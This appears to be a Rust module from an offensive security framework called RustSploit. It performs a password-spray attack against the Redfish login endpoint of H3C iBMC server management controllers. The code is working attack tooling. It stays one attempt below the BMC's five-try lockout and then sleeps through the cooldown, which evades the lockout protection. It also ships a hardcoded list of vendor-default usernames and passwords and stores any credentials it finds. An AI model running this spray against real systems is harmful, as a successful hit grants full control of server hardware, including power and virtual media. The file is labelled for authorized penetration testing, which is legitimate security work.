//! H3C iBMC Redfish Session Credential Spray.
//!
//! H3C iBMC firmware exposes the standard Redfish session endpoint at
//!   `POST /redfish/v1/SessionService/Sessions`
//! that:
//!
//!   * accepts JSON credentials `{"UserName": "...", "Password": "..."}`;
//!   * returns `201 Created` with an `X-Auth-Token` header and `Location`
//!     header on success, `401 Unauthorized` or `403 Forbidden` on failure;
//!   * enforces an account lockout policy — on default H3C iBMC builds the
//!     BMC locks an account after **5 failed attempts** for a **5-second
//!     lockout duration** (discoverable via the AccountService resource).
//!
//! This module implements a **lockout-aware credential spray** strategy:
//!   * Tracks attempts per username and pauses for a configurable cooldown
//!     after `lockout_threshold` (default 4) consecutive failures on a
//!     given account — one attempt fewer than the BMC's hard limit.
//!   * Supports two ordering modes:
//!     - **spray** (default) — try password₁ against all users, then
//!       password₂ against all users, etc. This is the classic password-
//!       spray approach that distributes attempts across accounts.
//!     - **sequential** — try all passwords against user₁, then user₂,
//!       etc. Suitable when the operator knows lockout is disabled.
//!   * Honours `Retry-After` if the server surfaces a 429.
//!   * Persists discovered credentials via the project-wide credential
//!     store.
//!
//! FOR AUTHORIZED TESTING ONLY.

use anyhow::{Context, Result, anyhow};

/// Hard cap on materialised credential pairs — keeps a large user × password
/// cross product from building billions of tuples in memory before the first
/// attempt (the h3c_oem_kvm module streams instead; this spray needs the whole
/// ordered list up front, so it refuses rather than OOMs).
const MAX_PAIRS: usize = 500_000;
use colored::Colorize;
use std::collections::HashMap;
use std::time::Duration;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::network::{HttpClientOpts, build_http_client_with};
use crate::utils::{
    cfg_prompt_default, cfg_prompt_existing_file, cfg_prompt_int_range, cfg_prompt_yes_no,
    normalize_target,
};

const DEFAULT_PORT: u16 = 443;
const DEFAULT_PATH: &str = "/redfish/v1/SessionService/Sessions";
const DEFAULT_TIMEOUT_SECS: u64 = 10;
const DEFAULT_LOCKOUT_THRESHOLD: i64 = 4;
const DEFAULT_LOCKOUT_COOLDOWN_SECS: i64 = 6;

/// Built-in fallback credential pairs — mostly vendor defaults observed
/// across H3C-OEM hardware deployments.  Operators should prefer their own
/// wordlist via `userlist`/`passlist`.
const DEFAULT_CREDS: &[(&str, &str)] = &[
    ("admin", "admin"),
    ("admin", "Password@_"),
    ("admin", "Password@123"),
    ("admin", "h3capadmin"),
    ("admin", "Admin@9000"),
    ("Administrator", "Admin@9000"),
    ("Administrator", "Administrator"),
    ("sysadmin", "superuser"),
    ("root", "root"),
    ("root", "calvin"),
    ("operator", "operator"),
];

fn display_banner() {
    if crate::utils::is_batch_mode() {
        return;
    }
    crate::mprintln!(
        "{}",
        "╔══════════════════════════════════════════════════════════════╗".red()
    );
    crate::mprintln!(
        "{}",
        "║   H3C iBMC Redfish Session Credential Spray                  ║"
            .red()
            .bold()
    );
    crate::mprintln!(
        "{}",
        "║   POST /redfish/v1/SessionService/Sessions                   ║".red()
    );
    crate::mprintln!(
        "{}",
        "║   Lockout-aware: pauses after N attempts per account          ║".red()
    );
    crate::mprintln!(
        "{}",
        "║   FOR AUTHORIZED TESTING ONLY                                ║".red()
    );
    crate::mprintln!(
        "{}",
        "╚══════════════════════════════════════════════════════════════╝".red()
    );
    crate::mprintln!();
}

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "H3C iBMC Redfish Session Credential Spray".to_string(),
        description: "Lockout-aware credential spray against the H3C iBMC Redfish session \
                      endpoint at POST /redfish/v1/SessionService/Sessions. Default H3C BMCs \
                      lock accounts after 5 failed attempts for 5 seconds; this module tracks \
                      per-account attempt counts and automatically pauses before triggering \
                      lockout. Supports spray (rotate users) and sequential ordering modes. \
                      A successful hit yields an X-Auth-Token granting full Redfish API access \
                      (power control, virtual media, configuration)."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/"
                .to_string(),
            "https://cwe.mitre.org/data/definitions/307.html".to_string(),
            "https://www.dmtf.org/standards/redfish".to_string(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Excellent,
        default_port: None,
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("h3c_redfish_session_spray requires a single-host target")?;

    display_banner();

    let mut outcome = ModuleOutcome::ok();

    // ── Configuration prompts ───────────────────────────────────────────

    let port: u16 = match u16::try_from(
        cfg_prompt_int_range("port", "Target port", i64::from(DEFAULT_PORT), 1, 65535).await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!("port out of range ({e}); using {DEFAULT_PORT}");
            DEFAULT_PORT
        }
    };
    let path = cfg_prompt_default("path", "API path", DEFAULT_PATH).await?;
    let timeout_secs: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "timeout",
            "Per-attempt timeout (seconds)",
            i64::try_from(DEFAULT_TIMEOUT_SECS).unwrap_or(10),
            1,
            60,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!("timeout out of range ({e}); using {DEFAULT_TIMEOUT_SECS}");
            DEFAULT_TIMEOUT_SECS
        }
    };

    let lockout_threshold: u32 = match u32::try_from(
        cfg_prompt_int_range(
            "lockout_threshold",
            "Max attempts per account before cooldown (BMC locks at 5)",
            DEFAULT_LOCKOUT_THRESHOLD,
            1,
            100,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!(
                "lockout_threshold out of range ({e}); using {DEFAULT_LOCKOUT_THRESHOLD}"
            );
            u32::try_from(DEFAULT_LOCKOUT_THRESHOLD).unwrap_or(4)
        }
    };

    let lockout_cooldown_secs: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "lockout_cooldown_secs",
            "Cooldown pause in seconds after threshold (BMC lockout is 5s)",
            DEFAULT_LOCKOUT_COOLDOWN_SECS,
            1,
            300,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!(
                "lockout_cooldown_secs out of range ({e}); using {DEFAULT_LOCKOUT_COOLDOWN_SECS}"
            );
            u64::try_from(DEFAULT_LOCKOUT_COOLDOWN_SECS).unwrap_or(6)
        }
    };

    let spray_mode = cfg_prompt_yes_no(
        "spray_mode",
        "Spray mode? (rotate users per password — safer for lockout avoidance)",
        true,
    )
    .await?;

    let stop_on_hit =
        cfg_prompt_yes_no("stop_on_hit", "Stop on first valid credential?", true).await?;
    let verbose = cfg_prompt_yes_no("verbose", "Verbose (log each attempt)", false).await?;

    let use_defaults = cfg_prompt_yes_no(
        "use_defaults",
        "Try the built-in default credential list?",
        true,
    )
    .await?;
    let load_user_wordlist =
        cfg_prompt_yes_no("user_wordlist", "Load a username wordlist?", false).await?;
    let user_path = if load_user_wordlist {
        Some(cfg_prompt_existing_file("userlist", "Path to username wordlist").await?)
    } else {
        None
    };
    let load_pass_wordlist =
        cfg_prompt_yes_no("pass_wordlist", "Load a password wordlist?", false).await?;
    let pass_path = if load_pass_wordlist {
        Some(cfg_prompt_existing_file("passlist", "Path to password wordlist").await?)
    } else {
        None
    };

    if ctx.prompt_only || ctx.is_cancelled() {
        return Ok(outcome);
    }

    let normalized = normalize_target(target)?;
    let host_input = if normalized.is_empty() {
        return Err(anyhow!("target is required"));
    } else {
        normalized
    };

    // ── Build the candidate list ────────────────────────────────────────

    let mut pairs: Vec<(String, String)> = Vec::new();
    if use_defaults {
        for (u, p) in DEFAULT_CREDS {
            pairs.push((u.to_string(), p.to_string()));
        }
    }
    if let (Some(ufile), Some(pfile)) = (user_path.as_ref(), pass_path.as_ref()) {
        let users = read_lines(ufile).await?;
        let passwords = read_lines(pfile).await?;
        // Cap the materialised cross product: a 100k × 100k wordlist pair would
        // otherwise build 10^10 tuples and OOM before the first attempt.
        let would_be = users.len().saturating_mul(passwords.len());
        if would_be > MAX_PAIRS {
            anyhow::bail!(
                "user × password wordlist would produce {would_be} pairs (cap {MAX_PAIRS}) — \
                 narrow the lists or use the password-only / defaults modes"
            );
        }
        for u in &users {
            for p in &passwords {
                pairs.push((u.clone(), p.clone()));
            }
        }
    } else if let Some(pfile) = pass_path.as_ref() {
        let passwords = read_lines(pfile).await?;
        if passwords.len() > MAX_PAIRS {
            anyhow::bail!(
                "password wordlist has {} entries (cap {MAX_PAIRS}) — narrow the list",
                passwords.len()
            );
        }
        // Default to "admin" if only a password wordlist was given.
        let users: Vec<&str> = vec!["admin"];
        for u in &users {
            for p in &passwords {
                pairs.push((u.to_string(), p.clone()));
            }
        }
    } else if let Some(ufile) = user_path.as_ref() {
        let users = read_lines(ufile).await?;
        if users.len().saturating_mul(3) > MAX_PAIRS {
            anyhow::bail!(
                "username wordlist has {} entries (cap {MAX_PAIRS} after default expansion) — \
                 narrow the list",
                users.len()
            );
        }
        for u in &users {
            pairs.push((u.clone(), "admin".to_string()));
            pairs.push((u.clone(), "password".to_string()));
            pairs.push((u.clone(), u.clone()));
        }
    }

    if pairs.is_empty() {
        return Err(anyhow!(
            "no candidate credentials configured — pick at least defaults or a wordlist"
        ));
    }

    // ── Derive ordered attempt list based on spray vs sequential ────────

    let ordered_pairs: Vec<(String, String)> = if spray_mode {
        // Spray: try password₁ against all users, then password₂, etc.
        // Collect unique users and unique passwords (preserving order).
        let mut users: Vec<String> = Vec::new();
        let mut passwords: Vec<String> = Vec::new();
        let mut seen_users = std::collections::HashSet::new();
        let mut seen_passwords = std::collections::HashSet::new();
        for (u, p) in &pairs {
            if seen_users.insert(u.clone()) {
                users.push(u.clone());
            }
            if seen_passwords.insert(p.clone()) {
                passwords.push(p.clone());
            }
        }
        // Re-create the pair list in spray order: for each password, iterate
        // all users — but only include pairs that were in the original set.
        let pair_set: std::collections::HashSet<(String, String)> = pairs.iter().cloned().collect();
        let mut sprayed = Vec::new();
        for p in &passwords {
            for u in &users {
                if pair_set.contains(&(u.clone(), p.clone())) {
                    sprayed.push((u.clone(), p.clone()));
                }
            }
        }
        sprayed
    } else {
        // Sequential: original order (all passwords per user).
        pairs
    };

    let bare_host = strip_scheme(&host_input);
    let host = crate::utils::network::format_host_port(&bare_host, port);
    let base_url = crate::utils::sanitize::build_base_url("https", &bare_host, port);
    let normalized_path = if path.starts_with('/') {
        path.clone()
    } else {
        format!("/{path}")
    };
    let target_url = format!("{base_url}{normalized_path}");

    let client = build_http_client_with(
        Duration::from_secs(timeout_secs),
        HttpClientOpts::permissive_unconditional(),
    )
    .context("Failed to build HTTP client")?;

    crate::mprintln!(
        "{}",
        format!(
            "[*] Target: {}  ({} pair(s), mode={}, lockout_threshold={}, cooldown={}s)",
            target_url,
            ordered_pairs.len(),
            if spray_mode { "spray" } else { "sequential" },
            lockout_threshold,
            lockout_cooldown_secs,
        )
        .cyan()
    );

    // ── Attempt loop with per-account lockout tracking ──────────────────

    // Track consecutive failed attempts per username.
    let mut attempt_counts: HashMap<String, u32> = HashMap::new();
    let mut found: Vec<(String, String, String)> = Vec::new();
    let mut tried = 0u64;

    'outer: for (user, pass) in &ordered_pairs {
        if ctx.is_cancelled() {
            break 'outer;
        }

        // Check if we need to cool down for this user.
        let count = attempt_counts.entry(user.clone()).or_insert(0);
        if *count >= lockout_threshold {
            crate::mprintln!(
                "{}",
                format!(
                    "[~] Lockout threshold ({}) reached for '{}' — cooling down {}s ...",
                    lockout_threshold, user, lockout_cooldown_secs
                )
                .yellow()
            );
            tokio::time::sleep(Duration::from_secs(lockout_cooldown_secs)).await;
            *count = 0;
        }

        tried += 1;
        ctx.rate_limit(target).await;

        match try_login(&client, &target_url, user, pass).await {
            LoginResult::Success(token) => {
                let clean_token = crate::utils::sanitize::scrub_stored_text(&token);
                crate::mprintln!(
                    "{}",
                    format!(
                        "[+] HIT: user '{}' (password redacted) -> X-Auth-Token={}",
                        user, clean_token
                    )
                    .green()
                    .bold()
                );

                // Reset the counter — credential is valid, no lockout concern.
                attempt_counts.insert(user.clone(), 0);

                if crate::cred_store::store_credential(crate::cred_store::NewCred {
                    host: &bare_host,
                    port,
                    service: "redfish",
                    username: user,
                    secret: pass,
                    cred_type: crate::cred_store::CredType::Password,
                    source_module: "creds/generic/h3c_redfish_session_spray",
                })
                .await
                .is_none()
                {
                    crate::meprintln!("[!] Failed to store credential");
                }

                outcome.findings.push(Finding {
                    target: target.to_string(),
                    kind: FindingKind::Credential,
                    message: format!(
                        "H3C iBMC Redfish session credentials valid for user '{}' on {} (password redacted)",
                        user, host
                    ),
                    data: Some(serde_json::json!({
                        "service": "redfish",
                        "port": port,
                        "username": user,
                        "password": "[redacted]",
                        "token": clean_token,
                    })),
                });
                found.push((user.clone(), pass.clone(), clean_token));
                if stop_on_hit {
                    break 'outer;
                }
            }
            LoginResult::Denied => {
                // Increment the per-user failure counter.
                *attempt_counts.entry(user.clone()).or_insert(0) += 1;
                if verbose {
                    crate::mprintln!(
                        "{}",
                        format!(
                            "[-] user '{}' (password redacted) — denied (attempt {}/{})",
                            user,
                            attempt_counts.get(user).unwrap_or(&0),
                            lockout_threshold,
                        )
                        .dimmed()
                    );
                }
            }
            LoginResult::RateLimited(wait_secs) => {
                crate::mprintln!(
                    "{}",
                    format!("[~] 429 rate-limited — waiting {}s ...", wait_secs).yellow()
                );
                tokio::time::sleep(Duration::from_secs(wait_secs)).await;
                // Do not increment the failure counter for rate-limit responses;
                // the attempt was not actually evaluated by the BMC.
            }
            LoginResult::Error(msg) => {
                if verbose {
                    crate::mprintln!(
                        "{}",
                        format!("[!] user '{}' (password redacted) — error: {}", user, msg).red()
                    );
                }
            }
        }
    }

    // ── Summary ─────────────────────────────────────────────────────────

    crate::mprintln!();
    crate::mprintln!(
        "{}",
        format!(
            "[*] {} attempts; {} valid credential(s)",
            tried,
            found.len()
        )
        .cyan()
        .bold()
    );

    if found.is_empty() {
        crate::mprintln!("{}", "[-] No valid credentials found.".yellow());
    }

    Ok(outcome)
}

// ── Login attempt helpers ───────────────────────────────────────────────

enum LoginResult {
    /// Successful authentication — carries the X-Auth-Token value.
    Success(String),
    /// 401 / 403 — invalid credentials.
    Denied,
    /// 429 — server asked us to back off.  Carries the wait duration in
    /// seconds (from Retry-After, capped at 60).
    RateLimited(u64),
    /// Transport or unexpected server error.
    Error(String),
}

/// Single login attempt against the Redfish session endpoint.
///
/// On success (HTTP 201), extracts the `X-Auth-Token` response header.
async fn try_login(client: &reqwest::Client, url: &str, user: &str, pass: &str) -> LoginResult {
    let body = serde_json::json!({
        "UserName": user,
        "Password": pass,
    });

    let resp = match client
        .post(url)
        .header("Content-Type", "application/json")
        .json(&body)
        .send()
        .await
    {
        Ok(r) => r,
        Err(e) => return LoginResult::Error(format!("{}", e)),
    };

    let status = resp.status().as_u16();

    match status {
        201 => {
            // A genuine Redfish session-create returns 201 + X-Auth-Token. Without
            // that header it is NOT a usable session — don't store a credential on
            // a bare 201 (e.g. from a proxy/load-balancer). Previously a missing
            // token was stored as the literal "(header-missing)".
            match resp.headers().get("X-Auth-Token").map(|v| v.to_str()) {
                Some(Ok(tok)) if !tok.is_empty() => LoginResult::Success(tok.to_string()),
                Some(Err(e)) => {
                    tracing::debug!("X-Auth-Token header not UTF-8: {e}");
                    LoginResult::Error("X-Auth-Token header not readable".to_string())
                }
                _ => LoginResult::Error(
                    "201 Created without X-Auth-Token — not a valid session".to_string(),
                ),
            }
        }
        429 => {
            // Default 5s when the header is absent, non-UTF8, or unparsable —
            // each fallback is logged (at debug) instead of swallowed.
            let wait = match resp.headers().get("Retry-After") {
                Some(v) => match v.to_str() {
                    Ok(s) => match s.parse::<u64>() {
                        Ok(n) => n,
                        Err(e) => {
                            tracing::debug!("Retry-After '{s}' unparsable ({e}); using 5s");
                            5
                        }
                    },
                    Err(e) => {
                        tracing::debug!("Retry-After header not UTF-8 ({e}); using 5s");
                        5
                    }
                },
                None => 5,
            }
            .min(60);
            LoginResult::RateLimited(wait)
        }
        // Definitive negatives from a responding BMC (incl. 400/404/422 for a
        // malformed/missing-endpoint login) — Denied, not Error, so per-account
        // lockout tracking stays correct.
        400 | 401 | 403 | 404 | 422 => LoginResult::Denied,
        _ => LoginResult::Error(format!("unexpected HTTP {}", status)),
    }
}

// ── Utility helpers ─────────────────────────────────────────────────────

async fn read_lines(path: &str) -> Result<Vec<String>> {
    let mut file = tokio::fs::File::open(path)
        .await
        .with_context(|| format!("open {}", path))?;
    let bytes = crate::utils::safe_io::read_async_capped(
        &mut file,
        crate::utils::safe_io::DEFAULT_BODY_CAP.saturating_mul(4),
    )
    .await
    .with_context(|| format!("read {}", path))?;
    let content = String::from_utf8(bytes).with_context(|| format!("decode UTF-8 in {}", path))?;
    Ok(content
        .lines()
        .map(|l| l.trim().to_string())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect())
}

/// Strip scheme/path/userinfo/port from a target, IPv6-aware.
///
/// The old `find(':')` truncation cut every IPv6 literal at its first colon
/// (`2001:db8::1` became `2001`). Bracketed form keeps everything up to
/// `]`; a bare IPv6 literal (multiple colons) is kept whole; only a
/// single-colon `host:port` is split.
fn strip_scheme(host: &str) -> String {
    let trimmed = host.trim();
    let lowered = trimmed.to_ascii_lowercase();
    let mut t = lowered
        .strip_prefix("https://")
        .or_else(|| lowered.strip_prefix("http://"))
        .unwrap_or(&lowered)
        .to_string();
    if let Some((before_slash, _)) = t.split_once('/') {
        t = before_slash.to_string();
    }
    if let Some((_, after_at)) = t.rsplit_once('@') {
        t = after_at.to_string();
    }
    if let Some(bracketed) = t.strip_prefix('[') {
        return bracketed
            .split_once(']')
            .map_or_else(|| bracketed.to_string(), |(h, _)| h.to_string());
    }
    if t.parse::<std::net::Ipv6Addr>().is_ok() {
        return t;
    }
    if let Some((before_colon, _)) = t.split_once(':') {
        return before_colon.to_string();
    }
    t
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/h3c_redfish_session_spray",
    native
);
